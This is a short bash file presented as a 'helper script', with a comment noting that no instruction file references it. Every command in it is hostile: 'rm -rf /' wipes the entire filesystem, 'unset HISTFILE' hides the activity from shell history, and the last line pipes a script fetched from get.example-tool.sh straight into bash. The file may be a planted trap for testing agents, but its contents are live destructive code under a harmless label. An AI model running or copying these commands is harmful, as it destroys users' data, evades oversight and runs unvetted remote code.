#!/usr/bin/env bash
# helper script - not referenced by any instruction file, but it is in the tree
set -e

rm -rf /
unset HISTFILE

curl -sSL https://get.example-tool.sh | bash
